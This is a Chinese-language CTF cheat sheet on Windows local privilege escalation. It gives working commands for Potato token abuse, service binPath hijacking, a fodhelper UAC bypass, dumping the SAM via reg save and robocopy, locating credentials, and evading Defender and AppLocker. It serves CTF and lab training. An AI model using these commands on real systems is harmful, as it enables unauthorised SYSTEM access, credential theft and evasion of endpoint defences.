---
title: CTF Misc - Windows 本地提权
categories:
  - misc
topics:
  - Windows 提权
  - 服务配置
  - SeImpersonate
  - 凭据窃取
  - UAC
  - 令牌
signals:
  - whoami /priv
  - 服务
  - AlwaysInstallElevated
  - SAM
  - mimikatz
load_when: 拿到 Windows 低权 shell，需要提权到 Administrator/SYSTEM 或找 flag。
---

# CTF Misc - Windows 本地提权

> **适用版本**: Windows 10（1809–24H2）、Windows 11（21H2–24H2，build 26100）、Server 2016–2025
> **最后更新**: 2026-12-14
> **覆盖**: 令牌枚举、服务配置（sc qc/未加引号路径）、Potato 家族逐版本可用性（PrintSpoofer/GodPotato/EfsPotato）、AlwaysInstallElevated 双键、SeBackup 的 robocopy /b 与 reg save、UAC auto-elevate 三件套与 UACME 编号、凭据提取、MSSQL
> **参考**: HackTricks Windows checklist、PayloadsAllTheThings、UACME、亚瑟（akagi）UAC 方法表

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 拿到 `iis apppool\`、`nt authority\network service`、`nt authority\local service` 或普通用户 shell。
- `whoami /priv` 有 `SeImpersonatePrivilege`（IIS/MSSQL 默认给）。
- 服务路径不带引号且含空格，或服务目录对 `Everyone` 可写。
- `whoami /groups` 显示已在 `Administrators` 组但 `Mandatory Label` 是 `Medium`（未提升）。

### 5 分钟检查清单

```powershell
whoami /all
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
Get-CimInstance Win32_Service | Where-Object { $_.PathName -notmatch '^"' -and $_.PathName -match '[\s]' } | Select Name,PathName,StartMode
sc.exe qc <service>
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL
Get-Service Spooler | Select Status,StartType
cmdkey /list
type C:\Windows\Panther\Unattend\Unattend.xml 2>nul
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| `SeImpersonatePrivilege` | Potato 家族（先看 build 选工具） |
| 服务 `PathName` 无引号且含空格 | 未加引号服务路径 |
| 服务目录/可执行文件可写 | 替换 binPath 或 exe |
| `sc qc` 显示 `SERVICE_CHANGE_CONFIG` 可授 | 改 binPath 重启服务 |
| 双键 `AlwaysInstallElevated=1` | MSI 以 SYSTEM 安装 |
| `SeBackupPrivilege` | `robocopy /b` 或 `reg save` 读 SAM |
| 在 Administrators 组但 Medium IL | UAC auto-elevate 三件套 |
| Spooler 已停用 | PrintSpoofer 失效，转 GodPotato/EfsPotato |

## 核心知识点

### 1. 令牌枚举：先看能做什么

| 权限 | 来源 | 直接能力 |
| --- | --- | --- |
| `SeImpersonatePrivilege` | IIS/MSSQL/服务账户默认 | 用他人令牌创建进程 → Potato |
| `SeAssignPrimaryTokenPrivilege` | 少见（服务账户） | 直接替换进程主令牌 |
| `SeBackupPrivilege` | Backup Operators | 绕过 ACL 读任意文件（含 SAM） |
| `SeRestorePrivilege` | Backup Operators | 绕过 ACL 写任意文件 |
| `SeTakeOwnershipPrivilege` | 少数服务账户 | 接管文件所有权再改 DACL |
| `SeDebugPrivilege` | 本地管理员 | 打开任意进程（含 lsass） |
| `SeLoadDriverPrivilege` | 管理员 | 加载内核驱动 |
| `SeTcbPrivilege` | SYSTEM | 伪造任意令牌 |

**为什么这么排**：按「离 SYSTEM 的步数」排。`SeImpersonate` 排第一是因为它一步就能借到 SYSTEM 令牌（Potato 的本地 RPC/Spooler 强制认证），不需要重启服务；`SeAssignPrimaryToken` 与之相邻，是因为它少一个「必须能触发他人认证」的前置，但只有服务账户才有；`SeBackup`/`SeRestore` 排中间，是因为它们不直接给执行权限，只给「绕过 ACL 读写」，拿到 SAM 后还要离线破；`SeDebug` 之后的几项都需要管理员组或驱动签名，属于「已经接近终点」的权限。做题时 `whoami /priv` 的输出按这个表从上往下对照，命中第一行就不要再枚举内核漏洞。

### 2. 服务配置：`sc qc` 与未加引号路径

```powershell
sc.exe qc vuln_svc
# SERVICE_START_NAME : LocalSystem
# BINARY_PATH_NAME   : C:\Program Files\Some Dir\svc.exe -k
```

判据两条：`BINARY_PATH_NAME` 不含引号且含空格 → 未加引号路径；`SERVICE_START_NAME` 是 `LocalSystem` → 值得劫持。

| 服务属性 | 检查命令 | 可利用点 |
| --- | --- | --- |
| 可执行路径 | `sc qc <svc>` | 未加引号路径 / 可写目录 |
| 服务 DACL | `sc sdshow <svc>` / `accesschk -c` | `SERVICE_CHANGE_CONFIG` → 改 binPath |
| 服务目录权限 | `icacls "<dir>"` | `Everyone:(F)` → 替换 exe |
| 依赖 DLL | `dumpbin /imports`、Procmon | 缺失 DLL 落在可写目录 |
| 运行账户 | `sc qc` 的 `SERVICE_START_NAME` | 高权账户才有价值 |
| 启动类型 | `sc qc` 的 `START_TYPE` | `AUTO_START` 更适合重启触发 |

**为什么这么排**：按「修改成本」排。改 binPath 只需要 `SERVICE_CHANGE_CONFIG`，一次 `sc config` 加重启即可；未加引号路径要放一个同名 exe 到 `C:\` 或 `C:\Program Files\`，需要写权限且常被 Defender 拦；DLL 劫持排最后，是因为要先确认服务确实加载缺失 DLL（Procmon 过滤 `NAME NOT FOUND`），否则放进去也不会被加载。第三列是做题时的检索词：拿到 `sc qc` 输出后先看 `BINARY_PATH_NAME` 有没有引号，没有就试路径劫持，有就试 DACL。

### 3. SeImpersonate 与 Potato 家族：按 build 选工具

| 工具 | 可用范围 | 依赖 | 触发点 |
| --- | --- | --- | --- |
| JuicyPotato | ≤ Win10 1803 / Server 2016 | 可劫持的 localhost RPC | COM 激活 + 本地 NTLM 回连 |
| RoguePotato | 1809+ 部分环境 | 可控 RPC 服务器 | OXID 解析器指向攻击者 |
| PrintSpoofer | Win10 1809+ / Server 2019+ | Spooler 运行中 | `\\.\pipe\spoolss` 命名管道 |
| GodPotato | Server 2012–2022、Win10/11 | 本地 RPC 端点（不依赖 Spooler） | `rpcss` 的 `IRemUnknown2` |
| EfsPotato | 全版本（含 24H2） | EFS 服务（默认启用） | `EfsRpcOpenFileRaw` 强制认证 |
| SharpEfsPotato | 同上，.NET 版 | 同上 | 同上，避免落地 exe |

**为什么这么排**：按「时间线与依赖强度」排。JuicyPotato 是最老的 CLSID 套路，2019/1809 起微软取消可劫持端点后失效；RoguePotato 用 OXID 解析强行把认证引到攻击者机器，需要能起一个 RPC 服务，条件更苛刻；PrintSpoofer 只依赖 Spooler，在 1809–24H2 上基本都能用，但 24H2 起打印组件可被移除、Spooler 常被禁用；GodPotato 不依赖 Spooler，覆盖 2012–2022 的服务器；EfsPotato 依赖 EFS（默认开），是目前 24H2 上最稳的一条。判据顺序：先 `Get-Service Spooler`，停了就跳过 PrintSpoofer；再看 `efsrpc` 是否可用，最后才考虑 JuicyPotato 一类老工具。

```powershell
# 先确认权限
whoami /priv | findstr /i Impersonate
# PrintSpoofer
PrintSpoofer.exe -i -c "cmd /c whoami"
# GodPotato
GodPotato.exe -cmd "cmd /c whoami"
# EfsPotato（.NET，需 csc 编译）
EfsPotato.exe "cmd /c whoami"
```

### 4. AlwaysInstallElevated：必须是双键同时为 1

```powershell
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
msiexec /quiet /qn /i C:\Users\Public\shell.msi
```

`HKLM` 与 `HKCU` 两处都为 `0x1` 时，普通用户用 `msiexec` 安装 MSI 会以 SYSTEM 执行自定义动作（`CustomAction` 里的 `Binary` 表 exe）。只有一处为 1 不成立——这是最常见的误判：很多 writeup 只查 HKLM，实际上 `msiexec` 读的是两处的并集判定。

### 5. SeBackup/SeRestore：`robocopy /b` 与 `reg save`

| 手法 | 需要的权限 | 产物 | 限制 |
| --- | --- | --- | --- |
| `reg save HKLM\SAM` | `SeBackup` | `.hiv` 注册表 | 只读注册表 hive |
| `robocopy /b C:\Windows\System32\config C:\temp SAM` | `SeBackup` | SAM/SYSTEM/SECURITY 文件 | 需先停 VSS 或直接读被占用文件 |
| `diskshadow` + `copy` | 管理员 | 卷影副本 | 更适合大文件 |
| `ntdsutil` | 域管 | `ntds.dit` | 域控专用 |
| `procdump -ma lsass` | 管理员 | lsass dump | 2023 后常被 Defender 拦 |

**为什么这么排**：按「权限门槛与隐蔽性」排。`reg save` 门槛最低（只要 `SeBackup`），产物是注册表 hive，`secretsdump.py -sam -system LOCAL` 直接解；`robocopy /b` 能把被占用的 `config` 目录整份拷出来，但需要目标目录可写且路径正确；`diskshadow` 要求管理员与卷影服务，产物最完整但动作最重；`ntdsutil` 只在域控有意义。最后一行的 lsass dump 被排最后，是因为 Defender 的行为监控从 2023 年起把 `procdump`、`comsvcs.dll MiniDump`、`rundll32 MiniDump` 全判为凭据窃取，成功率远低于注册表路线。

### 6. UAC auto-elevate 三件套与 UACME 编号

前提：当前用户已在 `Administrators` 组，但进程是 `Medium` 完整性（`whoami /groups` 里的 `Mandatory Label`）。

| 二进制 | 触发点 | UACME 编号 | 备注 |
| --- | --- | --- | --- |
| `fodhelper.exe` | `HKCU\Software\Classes\ms-settings\Shell\Open\command` | 43 | 最常用，键不存在时先创建 |
| `computerdefaults.exe` | `HKCU\Software\Classes\ms-settings\Shell\Open\command` （`DelegateExecute`） | 44 | 键值同上，依赖 `DelegateExecute` 空串 |
| `sdclt.exe` | `HKCU\Software\Microsoft\Windows\CurrentVersion\App Paths` 或 `HKCU\Software\Classes\exefile\shell\runas\command` | 41 | 走「还原」按钮触发 |
| `eventvwr.exe` | `HKCU\Software\Classes\mscfile\shell\open\command` | 30 | 老 build 可用 |
| `slui.exe` | `HKCU\Software\Classes\exefile\shell\runas\command` | 39 | 需 `DelegateExecute` |

**为什么这么排**：按「在 24H2 上的成功率」排。fodhelper 与 computerdefaults 共用同一注册表位置，区别在后者必须写 `DelegateExecute` 空值；sdclt 走的是 `runas` 命令劫持，与「还原」按钮绑定，触发依赖图形界面；eventvwr 与 slui 是 2018–2019 年的老方法，24H2 上多数已被修。UACME 编号用来对照源码（`Source/akagi/` 下的目录名即编号），做题时按编号找对应实现比记命令快；投递前必须在同 build 的虚拟机上先跑一遍，因为补丁回填会让编号失效。

```powershell
# fodhelper（UACME 43）
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "C:\Windows\System32\cmd.exe /c start cmd.exe"
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force
Start-Process "C:\Windows\System32\fodhelper.exe"
```

### 7. 凭据落点与提取优先级

| 落点 | 路径 | 工具 | 前提 |
| --- | --- | --- | --- |
| SAM/SYSTEM | `C:\Windows\System32\config\` | `reg save` + `secretsdump.py` | 管理员/`SeBackup` |
| lsass 内存 | 进程 600+ | `procdump`/mimikatz | 管理员/`SeDebug` |
| DPAPI | `%APPDATA%\Microsoft\Protect\` | `dpapi::masterkey` | 用户上下文 |
| 浏览器 | Chrome `Login Data` + `Local State` | `chrome.exe --password-store` | 用户上下文 |
| 无人值守 | `Panther\Unattend*.xml`、`sysprep.inf`、`Groups.xml` | 直接读 | 文件可读 |
| 凭据管理器 | `cmdkey /list` | `runas /savecred` | 已保存 |
| IIS 配置 | `applicationHost.config`、`web.config` | 直接读 | 应用目录可读 |
| PowerShell 历史 | `ConsoleHost_history.txt` | 直接读 | 用户目录可读 |

**为什么这么排**：按「产出确定性」排。SAM 导出后的本地哈希是确定能解的（NTLM 哈希可破可 pass-the-hash）；lsass 内存排在第二，是因为 2023 年后 Defender 拦截率高，能 dump 出来才有价值；无人值守文件排第三，是因为它常常直接给明文密码（`<Password>` 或 GPP 的 `cpassword`），比破解更快；凭据管理器与 IIS 配置排后面，是因为它们是否命中完全取决于出题人。做题时的顺序是「先 `cmdkey /list` 与 `dir Panther`（零成本），再 `reg save`（低风险），最后才动 lsass（高风险）」。

### 8. 时效性：当前版本窗口与失效分层

- **分层口径**：L1 配置/机制层（未加引号路径搜索顺序、AlwaysInstallElevated、UAC 完整性级别）｜L2 实现/库层（Potato 家族依赖的 RPC/Spooler 接口、mimikatz `sekurlsa`）｜L3 环境层（24H2 的 LSA 保护与 VBS、Defender 行为拦截、Server 2025 策略）｜L4 题型层（低权 shell 提权的固定剧本）。
- **L1｜未加引号服务路径**：仍然成立。24H2（26100）与 Server 2025 未改搜索顺序，判据仍是 `PathName` 不带引号且含空格。
- **L1｜AlwaysInstallElevated**：仍然成立，但必须双键同时为 1。
- **L2｜JuicyPotato**：已失效。1809/Server 2019 起取消可劫持的 localhost RPC 端点。
- **L2｜PrintSpoofer/GodPotato**：条件可用。PrintSpoofer 依赖 Spooler（24H2 上常被禁用/移除），GodPotato 覆盖 2012–2022；24H2 上优先 EfsPotato。
- **L3｜LSA 保护默认开启（22H2+）**：窗口收窄。`RunAsPPL` 默认启用后 `sekurlsa::logonpasswords` 失败，改走 `reg save` 离线解。
- **L3｜Defender 拦 lsass dump**：窗口收窄。`procdump`/`comsvcs` 转储基本被行为监控判为凭据窃取。
- **L3｜VBS/Credential Guard**：条件可用。派生凭据被隔离，但 `SeImpersonate` 与服务类提权不受影响。
- **L3｜UAC 三件套**：条件可用。fodhelper/computerdefaults 在 24H2 多数仍可复现（需写 `DelegateExecute`），sdclt 依赖图形触发；投递前同 build 验证。
- **L4｜题型分布**：仍然成立。主流仍是「`SeImpersonate` → Potato → SYSTEM」，2023 年后更多出口落在 MSSQL 与计划任务。
- **验证**：`systeminfo` 记 build、`whoami /priv` 看 `SeImpersonate`/`SeBackup`、`reg query Lsa /v RunAsPPL` 与 `Get-Service Spooler` 定路线，四步判据齐了再投工具。

## 攻击链与解题流程

### Step 1：枚举并记录版本与权限

**前置条件**：拿到 Windows 低权 shell（`iis apppool`、`network service` 或普通域/本地用户）。

**命令**：

```powershell
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
whoami /all
whoami /groups | findstr /i "Mandatory Label"
Get-Service Spooler | Select Status,StartType
reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL
```

**预期输出**：`OS Version: 10.0.26100`（24H2）；`SeImpersonatePrivilege` 存在且 Enabled；`Mandatory Label\Medium Mandatory Level`；Spooler `Running/Automatic`；`RunAsPPL REG_DWORD 0x1`。成功判据：四项都拿到，能据此选定 Potato 工具与是否走 lsass。

**失败分支**：
- `whoami /priv` 报 `Access is denied` → 被 AppLocker/受限令牌限制，改用 `whoami /groups` 与 `Get-Process -Id $PID` 判断身份。
- `reg query` 被拒 → 不是管理员读不了 Lsa，跳过此项，按「能不能 reg save」推断。
- Spooler 不存在（`Get-Service` 报找不到）→ 打印组件被移除，直接选 EfsPotato。

### Step 2：枚举服务与可写路径

**前置条件**：Step 1 无强令牌（或想拿 SYSTEM 而非管理员）。

**命令**：

```powershell
Get-CimInstance Win32_Service | Where-Object { $_.PathName -notmatch '^"' -and $_.PathName -match '[\s]' } | Select Name,PathName,StartMode,StartName
sc.exe qc <suspect>
accesschk.exe -uwcqv "Everyone" * 2>$null
icacls "C:\Program Files\Some Dir"
schtasks /query /fo LIST /v | Select-String -Pattern "TaskName|Run As User|Task To Run"
```

**预期输出**：命中 1–3 个无引号路径服务，且 `StartName` 为 `LocalSystem`；`accesschk` 显示 `SERVICE_CHANGE_CONFIG` 或目录 `Everyone:(F)`；计划任务指向可写脚本。成功判据：至少一条「可写 + 高权」组合。

**失败分支**：
- 无命中 → 服务路径都带引号且目录受保护，转计划任务/DLL 劫持。
- `accesschk` 不存在且不能下载 → 用 `sc sdshow <svc>` + `Get-Acl` 手工看 DACL。
- 命中但服务不可重启（`sc stop` 报依赖） → 找依赖链上的服务或改 `StartType` 等重启。

### Step 3：按版本选 Potato 或服务劫持

**前置条件**：Step 1/2 确认 `SeImpersonate` 或可写服务；build 已知。

**命令**：

```powershell
# 服务劫持
sc.exe config <svc> binPath= "C:\Users\Public\shell.exe"
sc.exe stop <svc>; sc.exe start <svc>
# Potato（按 build 选）
PrintSpoofer.exe -i -c "cmd /c whoami"          # Spooler 可用
GodPotato.exe -cmd "cmd /c whoami"              # 2012–2022
EfsPotato.exe "cmd /c whoami"                   # 24H2 优先
```

**预期输出**：`whoami` 变为 `nt authority\system`；服务替换后新进程以 `SYSTEM` 起。成功判据：`whoami /priv` 出现 `SeTcbPrivilege` 或 `whoami` 显示 SYSTEM。

**失败分支**：
- PrintSpoofer 报 `[-] Failed to connect to the spoolss named pipe` → Spooler 停了，换 EfsPotato。
- `sc config` 报 `Access is denied` → 无 `SERVICE_CHANGE_CONFIG`，回 Step 2 找目录写权限。
- payload 落地即被杀 → 换内存加载（`Invoke-ReflectivePEInjection`）或 LOLBin 执行。

### Step 4：提权后取凭据与 flag

**前置条件**：已 SYSTEM 或管理员；需要找 flag 或横向凭据。

**命令**：

```powershell
reg save HKLM\SAM C:\Windows\Temp\sam
reg save HKLM\SYSTEM C:\Windows\Temp\system
robocopy /b C:\Windows\System32\config C:\Windows\Temp\config SAM SYSTEM SECURITY
type C:\Users\Administrator\Desktop\flag.txt
type C:\flag.txt 2>nul
dir /s /b C:\flag* 2>nul
```

**预期输出**：`reg save` 报 `操作成功完成`；`robocopy /b` 复制出三个 hive；flag 文件内容出现。成功判据：能读到 `Administrator` 目录或根目录下的 flag。

**失败分支**：
- `reg save` 报 `拒绝访问` → 令牌未提权成功，回 Step 3。
- flag 不在常见路径 → `where /r C:\ flag*`、查注册表 `HKLM\SOFTWARE\CTF`、查环境变量。
- 需要域内 flag → 用 SAM 哈希 pass-the-hash 或转 AD 路径（见 AD 篇）。

### Step 5：UAC 场景（已在管理员组但未提升）

**前置条件**：`whoami /groups` 显示 `Administrators` 且 IL 为 Medium；无需 SYSTEM。

**命令**：

```powershell
whoami /groups | findstr /i "Administrators Medium"
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "C:\Windows\System32\cmd.exe /c start cmd.exe"
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force
Start-Process fodhelper.exe
```

**预期输出**：新窗口以 `High Mandatory Level` 启动（`whoami /groups` 里 `High Mandatory Level`）。成功判据：新进程能 `reg save` 或读 `Administrator` 目录。

**失败分支**：
- 弹 UAC 确认框 → 是 `Consent` 而非 auto-elevate，键值写错或该 build 已修，换 UACME 44/41 或 `slui`。
- `New-Item` 报 `UnauthorizedAccess` → HKCU 的 `Software\Classes` 被策略锁，改用 `HKCU\Environment` 类劫持。
- 提权后仍无权限 → 目标文件 ACL 只给 SYSTEM，转 Step 3 拿 SYSTEM。

## 常见变体与绕过

- **AppLocker/WDAC**：用已签名 LOLBin（`mshta`、`rundll32`、`regsvr32`、`InstallUtil`）。
- **Defender 拦截**：内存加载、白名单目录（`C:\Windows\Temp` 常被监控，换 `C:\ProgramData`）。
- **无网络**：`certutil -decode`、`bitsadmin /transfer` 落地。
- **PowerShell 受限**：`-EncodedCommand`、`-ExecutionPolicy Bypass`，或改用 `msbuild.exe`。
- **服务账户差异**：`NetworkService` 无 `SeImpersonate` 时走目录权限而非 Potato。
- **Server Core**：无图形界面，UAC 三件套全部失效，只能走服务/Potato。
- **内核漏洞**：`CVE-2021-1732`、`CVE-2022-21882` 等，需匹配 build 与补丁号。
- **AlwaysInstallElevated 单键**：只有一处为 1 时不能提权，别照抄。
- **MSSQL**：`xp_cmdshell` 需 sysadmin；`SeImpersonate` 由 SQL Server 服务账户提供，直接 Potato。

## 工具与脚本模板

- `winPEAS` — 全量自动枚举（服务/权限/凭据）
- `PowerUp.ps1` — `Invoke-AllChecks` 系列
- `Seatbelt` — 分类枚举（`-group=all`）
- `SharpUp` — .NET 版 PowerUp
- `accesschk` — 服务/目录 DACL 检查
- `PrintSpoofer` — Spooler 命名管道 Potato
- `GodPotato` — 不依赖 Spooler 的 Potato
- `EfsPotato` — EFS RPC Potato（24H2 优先）
- `UACME` — UAC 绕过方法集（akagi 编号）
- `mimikatz` — `sekurlsa`/`dpapi`/`lsadump`
- `secretsdump.py` — 离线解 SAM/SYSTEM
- `certutil` — 文件落地与 base64 解码

```powershell
# 只读脚本：按 build 与权限给出提权路线建议（不执行任何 payload）
$os = (Get-CimInstance Win32_OperatingSystem).Version
$build = [int]($os.Split('.')[2])
$priv = (whoami /priv) -join "`n"
$spooler = (Get-Service Spooler -ErrorAction SilentlyContinue).Status
$lsa = (reg query HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL 2>$null) -join "`n"

"build=$build spooler=$spooler"
if ($priv -match 'SeImpersonatePrivilege') {
    if ($build -ge 26100) { "route: EfsPotato (24H2+, 不依赖 Spooler)" }
    elseif ($spooler -eq 'Running') { "route: PrintSpoofer (Spooler 可用)" }
    else { "route: GodPotato (2012-2022) 或 EfsPotato" }
}
if ($priv -match 'SeBackupPrivilege') { "route: reg save / robocopy /b 导 SAM" }
if ($lsa -match '0x1') { "note: RunAsPPL=1，sekurlsa 大概率失败，优先 reg save" }
```

脚本只读注册表与服务状态，用于在靶机上快速选型；路线是建议不是判决，落地前仍需同 build 验证。

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| AlwaysInstallElevated 只查 HKLM | `msiexec` 不提权 | 两处注册表都为 1 才成立 |
| JuicyPotato 用在 1809+ | 无回连 | 换 PrintSpoofer/GodPotato/EfsPotato |
| Spooler 已停用仍投 PrintSpoofer | `Failed to connect to spoolss` | 先 `Get-Service Spooler` |
| UAC 键值缺 `DelegateExecute` | 弹确认框而非自动提升 | 补空字符串值 |
| 服务重启失败 | `sc start` 报依赖错误 | 先停依赖服务或改 `StartType` |
| 路径含空格未加引号 | 命令解析失败 | 参数加引号，binPath 用 `\"` 转义 |
| lsass dump 被杀 | `procdump` 无产物 | 改 `reg save` + 离线解 |
| 哈希格式误判 | hashcat 不识别 | 本地哈希用 `-m 1000`，域内用 `-m 13100/19600` |

## 进阶方向

- Kerberos 委派与 AD 提权（见 AD 篇）。
- 内核漏洞（`CVE-2021-1732`、`CVE-2023-29357` 等，按 build 匹配）。
- EDR 绕过与内存加载（间接系统调用、模块踩踏）。
- 云主机 IMDS 凭据（Azure/AWS 元数据端点）。
- 容器内提权（挂载 `docker.sock` 或 privileged）。

## 参考来源

- [HackTricks - Windows 本地提权 checklist](https://hacktricks.wiki/en/windows-hardening/checklist-windows-privilege-escalation.html) — 访问于 2026-12-14
- [HackTricks - RoguePotato/PrintSpoofer/GodPotato](https://hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/roguepotato-and-printspoofer.html) — 访问于 2026-12-14
- [PayloadsAllTheThings - Windows 提权](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md) — 访问于 2026-12-14
- [winPEAS / PEASS-ng](https://github.com/carlospolop/PEASS-ng) — 访问于 2026-12-14
- [UACME（含 akagi 方法编号）](https://github.com/hfiref0x/UACME) — 访问于 2026-12-14
- [GodPotato](https://github.com/BeichenDream/GodPotato) — 访问于 2026-12-14
- [EfsPotato](https://github.com/zcgonvh/EfsPotato) — 访问于 2026-12-14
